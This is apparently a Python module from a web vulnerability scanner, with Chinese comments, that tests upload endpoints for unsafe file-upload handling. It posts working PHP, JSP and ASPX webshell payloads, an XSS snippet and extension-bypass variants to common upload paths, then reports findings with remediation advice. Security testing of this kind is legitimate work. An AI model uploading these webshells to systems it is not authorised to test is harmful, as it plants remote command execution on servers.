"""
不安全文件上传检测 POC
检测文件上传功能是否允许上传恶意文件（Webshell）
"""
from modules.poc.base import BasePOC
from modules.poc.base import ScanResult
from core.config import SEVERITY_CRITICAL
import re


class FileUploadRCEPOC(BasePOC):
    tags = ["file_upload", "rce"]
    name = "不安全文件上传"
    severity = SEVERITY_CRITICAL
    category = "文件上传"

    async def check(self):
        # 测试文件上传端点
        upload_endpoints = [
            "/upload", "/api/upload", "/file/upload", "/upload.php",
            "/admin/upload", "/attach", "/api/attach", "/image/upload",
            "/avatar", "/api/avatar", "/import", "/api/import",
        ]

        # 恶意文件内容
        test_files = [
            # (filename, content, content_type)
            ("test.php", "<?php system($_GET['cmd']); ?>", "application/x-php"),
            ("test.jsp", "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>", "application/x-jsp"),
            ("test.aspx", "<%@ Page Language=\"C#\" %><% System.Diagnostics.Process.Start(\"cmd.exe\"); %>", "application/x-aspx"),
            ("test.html", "<script>alert('XSS')</script>", "text/html"),
            ("test.php.jpg", "<?php system($_GET['cmd']); ?>", "image/jpeg"),
            ("test.php.png", "\x89PNG\r\n\x1a\n<?php phpinfo(); ?>", "image/png"),
        ]

        for endpoint in upload_endpoints:
            url = self._build_url(endpoint)
            try:
                # 先检查端点是否存在
                resp = await self.http.get(url)
                if not resp or resp.get("status", 0) == 404:
                    continue

                for filename, content, ctype in test_files[:3]:  # 限制测试数量
                    # 构造multipart上传请求
                    files = {"file": (filename, content, ctype)}
                    resp = await self.http.post(url, files=files)

                    if resp and resp.get("status") in [200, 201, 302]:
                        # 检查响应中是否包含上传路径
                        body = resp.get("text", "")
                        upload_path_patterns = [
                            r'upload[_/\\]([^"\']+)',
                            r'file[_/\\]([^"\']+)',
                            r'attach[_/\\]([^"\']+)',
                            r'\"(https?://[^"]+\.php)\"',
                            r'\"(https?://[^"]+\.jsp)\"',
                        ]
                        for pattern in upload_path_patterns:
                            match = re.search(pattern, body, re.IGNORECASE)
                            if match:
                                found_path = match.group(1)
                                self.logger.add_result(ScanResult(
                                    module="漏洞扫描",
                                    name=self.name,
                                    severity=self.severity,
                                    target=url,
                                    detail=f"文件上传端点 {endpoint} 可能未过滤恶意文件",
                                    evidence=f"上传文件: {filename}, 响应包含路径: {found_path}",
                                    solution="严格限制上传文件类型（白名单），检查文件内容（Magic Bytes），重命名上传文件"
                                ))
                                return True

            except Exception:
                continue

        return None